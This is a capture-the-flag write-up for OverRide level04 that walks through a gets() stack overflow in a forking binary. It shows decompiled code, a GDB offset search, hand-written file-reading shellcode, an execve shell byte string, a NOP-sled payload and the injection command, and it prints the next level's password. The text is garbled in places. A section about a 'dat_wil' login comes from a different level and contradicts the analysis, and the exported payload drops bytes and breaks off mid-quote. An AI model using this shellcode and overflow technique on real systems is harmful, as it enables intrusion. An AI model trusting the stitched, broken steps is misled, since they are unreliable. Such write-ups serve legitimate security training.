# Program behavior

The binary prints a string and prompts for a user input. After the user enters an arbitrary string, the program terminate with after printing `child is exiting...`. This indicates that we might deal with forks here.

```bash
level04@OverRide:~$ ./level04 
Give me some shellcode, k
test # provided user input
child is exiting...
level04@OverRide:~$ 
```

# Static analysis 

## Ghidra

After decompiling the binary with Ghidra we can verify our previous assumption by looking up the `main`. Ideed `fork()` is called and the respective child process is prompting for the user input.

**main**
```C
undefined4 main(void)

{
   int iVar1;
   char *pcVar2;
   byte bVar3;
   uint local_a4;
   char local_a0 [128];
   uint local_20;
   uint local_1c;
   long local_18;
   int local_14;
   
   bVar3 = 0;
   local_14 = fork();
   pcVar2 = local_a0;
   for (iVar1 = 0x20; iVar1 != 0; iVar1 = iVar1 + -1) {
      pcVar2[0] = '\0';
      pcVar2[1] = '\0';
      pcVar2[2] = '\0';
      pcVar2[3] = '\0';
      pcVar2 = pcVar2 + ((uint)bVar3 * -2 + 1) * 4;
   }
   local_18 = 0;
   local_a4 = 0;
   if (local_14 == 0) {
      prctl(1,1);
      ptrace(PTRACE_TRACEME,0,0,0);
      puts("Give me some shellcode, k");
      gets(local_a0);
   }
   else {
      do {
          wait(&local_a4);
          local_20 = local_a4;
          if (((local_a4 & 0x7f) == 0) ||
               (local_1c = local_a4, '\0' < (char)(((byte)local_a4 & 0x7f) + 1) >> 1)) {
             puts("child is exiting...");
             return 0;
          }
          local_18 = ptrace(PTRACE_PEEKUSER,local_14,0x2c,0);
      } while (local_18 != 0xb);
      puts("no exec() for you");
      kill(local_14,9);
   }
   return 0;
}
```

In addition we see that the user input is not checked. The variable for it is called `local_a0` and stores up to 128 bytes, but the respective `gets()` call does not check if the user entered string exceeds the memory. There is also no further input sanitization, so this seems to be a good start for an exploit.

But the decompiled code also reveals a security measure that was undertaken. It is not possible to use execv() here due to the use of `local_18 = ptrace(PTRACE_PEEKUSER,local_14,0x2c,0)` in the parent process. This makes the usual shellcode, that was injected in the previous levels, not usable.

## objdump

```bash
level04@OverRide:~$ objdump -d level04 

level04:     file format elf32-i386

[...]

080486c8 <main>:
 80486c8:	55                   	push   %ebp
 80486c9:	89 e5                	mov    %esp,%ebp
 80486cb:	57                   	push   %edi
 80486cc:	53                   	push   %ebx
 80486cd:	83 e4 f0             	and    $0xfffffff0,%esp
 80486d0:	81 ec b0 00 00 00    	sub    $0xb0,%esp
 80486d6:	e8 75 fe ff ff       	call   8048550 <fork@plt>
 80486db:	89 84 24 ac 00 00 00 	mov    %eax,0xac(%esp)
 80486e2:	8d 5c 24 20          	lea    0x20(%esp),%ebx
 80486e6:	b8 00 00 00 00       	mov    $0x0,%eax
 80486eb:	ba 20 00 00 00       	mov    $0x20,%edx
 80486f0:	89 df                	mov    %ebx,%edi
 80486f2:	89 d1                	mov    %edx,%ecx
 80486f4:	f3 ab                	rep stos %eax,%es:(%edi)
 80486f6:	c7 84 24 a8 00 00 00 	movl   $0x0,0xa8(%esp)
 80486fd:	00 00 00 00 
 8048701:	c7 44 24 1c 00 00 00 	movl   $0x0,0x1c(%esp)
 8048708:	00 
 8048709:	83 bc 24 ac 00 00 00 	cmpl   $0x0,0xac(%esp)
 8048710:	00 
 8048711:	75 56                	jne    8048769 <main+0xa1>
 8048713:	c7 44 24 04 01 00 00 	movl   $0x1,0x4(%esp)
 804871a:	00 
 804871b:	c7 04 24 01 00 00 00 	movl   $0x1,(%esp)
 8048722:	e8 19 fe ff ff       	call   8048540 <prctl@plt>
 8048727:	c7 44 24 0c 00 00 00 	movl   $0x0,0xc(%esp)
 804872e:	00 
 804872f:	c7 44 24 08 00 00 00 	movl   $0x0,0x8(%esp)
 8048736:	00 
 8048737:	c7 44 24 04 00 00 00 	movl   $0x0,0x4(%esp)
 804873e:	00 
 804873f:	c7 04 24 00 00 00 00 	movl   $0x0,(%esp)
 8048746:	e8 25 fe ff ff       	call   8048570 <ptrace@plt>
 804874b:	c7 04 24 03 89 04 08 	movl   $0x8048903,(%esp)
 8048752:	e8 a9 fd ff ff       	call   8048500 <puts@plt>
 8048757:	8d 44 24 20          	lea    0x20(%esp),%eax
 804875b:	89 04 24             	mov    %eax,(%esp)
 804875e:	e8 4d fd ff ff       	call   80484b0 <gets@plt>
 8048763:	e9 b2 00 00 00       	jmp    804881a <main+0x152>
 8048768:	90                   	nop
 8048769:	8d 44 24 1c          	lea    0x1c(%esp),%eax
 804876d:	89 04 24             	mov    %eax,(%esp)
 8048770:	e8 7b fd ff ff       	call   80484f0 <wait@plt>
 8048775:	8b 44 24 1c          	mov    0x1c(%esp),%eax
 8048779:	89 84 24 a0 00 00 00 	mov    %eax,0xa0(%esp)
 8048780:	8b 84 24 a0 00 00 00 	mov    0xa0(%esp),%eax
 8048787:	83 e0 7f             	and    $0x7f,%eax
 804878a:	85 c0                	test   %eax,%eax
 804878c:	74 1e                	je     80487ac <main+0xe4>
 804878e:	8b 44 24 1c          	mov    0x1c(%esp),%eax
 8048792:	89 84 24 a4 00 00 00 	mov    %eax,0xa4(%esp)
 8048799:	8b 84 24 a4 00 00 00 	mov    0xa4(%esp),%eax
 80487a0:	83 e0 7f             	and    $0x7f,%eax
 80487a3:	83 c0 01             	add    $0x1,%eax
 80487a6:	d0 f8                	sar    %al
 80487a8:	84 c0                	test   %al,%al
 80487aa:	7e 0e                	jle    80487ba <main+0xf2>
 80487ac:	c7 04 24 1d 89 04 08 	movl   $0x804891d,(%esp)
 80487b3:	e8 48 fd ff ff       	call   8048500 <puts@plt>
 80487b8:	eb 60                	jmp    804881a <main+0x152>
 80487ba:	c7 44 24 0c 00 00 00 	movl   $0x0,0xc(%esp)
 80487c1:	00 
 80487c2:	c7 44 24 08 2c 00 00 	movl   $0x2c,0x8(%esp)
 80487c9:	00 
 80487ca:	8b 84 24 ac 00 00 00 	mov    0xac(%esp),%eax
 80487d1:	89 44 24 04          	mov    %eax,0x4(%esp)
 80487d5:	c7 04 24 03 00 00 00 	movl   $0x3,(%esp)
 80487dc:	e8 8f fd ff ff       	call   8048570 <ptrace@plt>
 80487e1:	89 84 24 a8 00 00 00 	mov    %eax,0xa8(%esp)
 80487e8:	83 bc 24 a8 00 00 00 	cmpl   $0xb,0xa8(%esp)
 80487ef:	0b 
 80487f0:	0f 85 72 ff ff ff    	jne    8048768 <main+0xa0>
 80487f6:	c7 04 24 31 89 04 08 	movl   $0x8048931,(%esp)
 80487fd:	e8 fe fc ff ff       	call   8048500 <puts@plt>
 8048802:	c7 44 24 04 09 00 00 	movl   $0x9,0x4(%esp)
 8048809:	00 
 804880a:	8b 84 24 ac 00 00 00 	mov    0xac(%esp),%eax
 8048811:	89 04 24             	mov    %eax,(%esp)
 8048814:	e8 07 fd ff ff       	call   8048520 <kill@plt>
 8048819:	90                   	nop
 804881a:	b8 00 00 00 00       	mov    $0x0,%eax
 804881f:	8d 65 f8             	lea    -0x8(%ebp),%esp
 8048822:	5b                   	pop    %ebx
 8048823:	5f                   	pop    %edi
 8048824:	5d                   	pop    %ebp
 8048825:	c3                   	ret    
 8048826:	90                   	nop
 8048827:	90                   	nop
 8048828:	90                   	nop
 8048829:	90                   	nop
 804882a:	90                   	nop
 804882b:	90                   	nop
 804882c:	90                   	nop
 804882d:	90                   	nop
 804882e:	90                   	nop
 804882f:	90                   	nop
```

# GDB

Taking the ghidra code and the assembly code a good breaking point could be the return values to analyze the overflow of the variable the user input gets stored. During the child execution it is called after the getting the user input via gets(). The child process does not have any other purpose. The return value is calles at `0x0804881a`.

```gdb
level04@OverRide:~$ gdb -q level04 
Reading symbols from /home/users/level04/level04...(no debugging symbols found)...done.
(gdb) b *0x804881a
Breakpoint 1 at 0x804881a
(gdb) run <<< $(python -c 'print("0123456789" * 13)')
(gdb) run <<< $(python -c 'print("0123456789" * 15 + "AAAABBBBCCCC")')
Starting program: /home/users/level04/level04 <<< $(python -c 'print("0123456789" * 15 + "AAAABBBBCCCC")')
[New process 1737]
Give me some shellcode, k
[Switching to process 1737]

Breakpoint 1, 0x0804881a in main ()
(gdb) c
Continuing.

Program received signal SIGSEGV, Segmentation fault.
0x43434242 in ?? ()
```

The second return from the parent process is pointing to 0x43434242, what in our input string is "BBCC", just in little endian notation. So we can overwrite the return value to any other address. 


# Vulnerability identification

with the possibility to overflow the return value of the child to any other address, we have to find a way to get the passphrase without using execv(). One possibility could be to compile code that prints the passphrase directly.

```bash
dat_wil
```
The password check does not provide a shell or print the required .pass contents to go to the next level.

But the initial analysis reveals two potential vulnerabilities:

1. **Username input:** The program reads user input into a global variable using fgets with a maximum size of 256 bytes. The username verification only compares the first seven characters against the expected username, dat_wil. This means additional data after the expected username does not affect the comparison. However, the size of the destination object is only 100 bytes (theoretically 99 characters of input, as the last byte is reserved for the null-terminator) so the input can cause an out-of-bounds write because the destination is only 100 bytes while fgets is instructed to accept up to 255 characters.
2. **Password input:** The password is read into a 64-byte local stack buffer using fgets with a maximum size of 100 bytes. Since the function can write more data than the buffer can hold, this creates a stack-based buffer overflow. The overflow can corrupt adjacent stack data, including the saved frame pointer and return address.  

The exploitation approach is to investigate whether the overflow allows control over the return address and whether execution can be redirected to code placed in a suitable memory region. The feasibility of executing injected shellcode depends on the binary's memory protections and the target environment.

## Shellcode injection

fgets writes up to 255 bytes from the user input into the variable `a_user_name` and ends it with the null-terminator. Since a_user_name is only 100 bytes large, this allows an out-of-bounds write of up to 156 bytes beyond the variable.
The username verification only checks for the first 7 characters and does not contain a length check for the user input. 
That makes this user input a suitable place to put the shellcode `\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x89\xc1\x89\xc2\xb0\x0b\xcd\x80` which with 23 bytes is short enough to fit into the limit of 100 bytes, even when concatenating the expected username `dat_wil` in front of it to pass the username verification.

## Shellcode creation


```asm
.section .text
.global shellcode
.type shellcode, @function

shellcode:
    jmp 1f

shell:
    # -------------------------------------------------------------
    # 1. open(filename, flags) -> sys_open (syscall 5)
    # -------------------------------------------------------------
    pop %ebx                # Pop address of null-terminated filename into EBX
    xor %eax, %eax
    mov $5, %al             # sys_open
    xor %ecx, %ecx          # O_RDONLY (0)
    int $0x80

    # Test for open error (negative EAX)
    test %eax, %eax
    js exit_error
    mov %eax, %esi          # Save returned FD in ESI

    # -------------------------------------------------------------
    # 2. read(fd, buf, count) -> sys_read (syscall 3)
    # -------------------------------------------------------------
    xor %eax, %eax
    mov $0x80, %al      # EAX = 128 (Opcode: b0 80)
    sub %eax, %esp      # ESP = ESP - 128 (Opcode: 29 c4)
    xor %eax, %eax
    mov $3, %al             # sys_read
    mov %esi, %ebx          # File descriptor
    mov %esp, %ecx          # Point ECX to stack buffer
    xor %edx, %edx
    mov $128, %dl           # Read up to 128 bytes
    int $0x80

    # Check read return value
    test %eax, %eax
    js exit_error
    mov %eax, %edx          # EAX contains number of bytes actually read -> EDX for write

    # -------------------------------------------------------------
    # 3. write(stdout, buf, count) -> sys_write (syscall 4)
    # -------------------------------------------------------------
    xor %eax, %eax
    mov $4, %al             # sys_write
    xor %ebx, %ebx
    inc %ebx                # STDOUT_FILENO (1)
                            # ECX still points to buffer
                            # EDX holds byte count from sys_read
    int $0x80

    # -------------------------------------------------------------
    # 4. close(fd) -> sys_close (syscall 6)
    # -------------------------------------------------------------
    xor %eax, %eax
    mov $6, %al             # sys_close
    mov %esi, %ebx          # File descriptor
    int $0x80

    # -------------------------------------------------------------
    # 5. exit(0) -> sys_exit (syscall 1)
    # -------------------------------------------------------------
    xor %eax, %eax
    mov $1, %al             # sys_exit
    xor %ebx, %ebx          # Exit code 0
    int $0x80

exit_error:
    xor %eax, %eax
    mov $1, %al             # sys_exit
    xor %ebx, %ebx
    inc %ebx                # Exit code 1
    int $0x80

1:
    call shell
    .asciz "/home/users/level05/.pass"       # Filename string to open and read

.size shellcode, .-shellcode
```

```bash
gcc -m32 -fno-pie -fPIC -fno-stack-protector -c /tmp/shellcode.S -o /tmp/shellcode.o
```
```bash
objcopy -O binary -j .text /tmp/shellcode.o /tmp/shellcode.bin
```
```bash
xxd -p -c 0 /tmp/shellcode.bin | sed 's/../\\x&/g' | tr -d '\n'
```

```bash
\xeb\x4b\x5b\x31\xc0\xb0\x05\x31\xc9\xcd\x80\x85\xc0\x78\x35\x89\xc6\x31\xc0\xb0\x80\x29\xc4\x31\xc0\xb0\x03\x89\xf3\x89\xe1\x31\xd2\xb2\x80\xcd\x80\x85\xc0\x78\x1b\x89\xc2\x31\xc0\xb0\x04\x31\xdb\x43\xcd\x80\x31\xc0\xb0\x06\x89\xf3\xcd\x80\x31\xc0\xb0\x01\x31\xdb\xcd\x80\x31\xc0\xb0\x01\x31\xdb\x43\xcd\x80\xe8\xb0\xff\xff\xff\x2f\x68\x6f\x6d\x65\x2f\x75\x73\x65\x72\x73\x2f\x6c\x65\x76\x65\x6c\x30\x35\x2f\x2e\x70\x61\x73\x73\x00
```

## Shellcode injection

```bash
export PAYLOAD=$(python -c 'print "\x90"*100000 + "\xeb\x4b\x5b\x31\xc0\xb0\x05\x31\xc9\xcd\x80\x85\xc0\x78\x35\x89\xc6\x31\xc0\xb0\x80\x29\xc4\x31\xc0\xb0\x03\x89\xf3\x89\xe1\x80\x85\xc0\x78\x1b\x89\xc2\x31\xc0\xb0\x04\x31\xdb\x43\xcd\x80\x31\xc0\xb0\x06\x89\xf3\xcd\x80\x31\xc0\xb0\x01\x31\xdb\xcd\x80\x31\xc0\xb0\x01\x31\xdb\x43\xcd\x80\xe8\xb0\xff\x6d\x65\x2f\x75\x73\x65\x72\x73\x2f\x6c\x65\x76\x65\x6c\x30\x35\x2f\x2e\x70\x61\x73\x73\x00
```

## Calling Shellcode

In terminal:
```bash
(python -c 'print("\0"*156 + "\xae\x58\xfe\xff")'; cat) | ./level04
```

Output:

```
Give me some shellcode, k
3v8QLcN5SAhPaZZfEasfmXdwyR59ktDEMAwHF3aN
child is exiting...
```

This gives us the password for the next level.
```
3v8QLcN5SAhPaZZfEasfmXdwyR59ktDEMAwHF3aN
```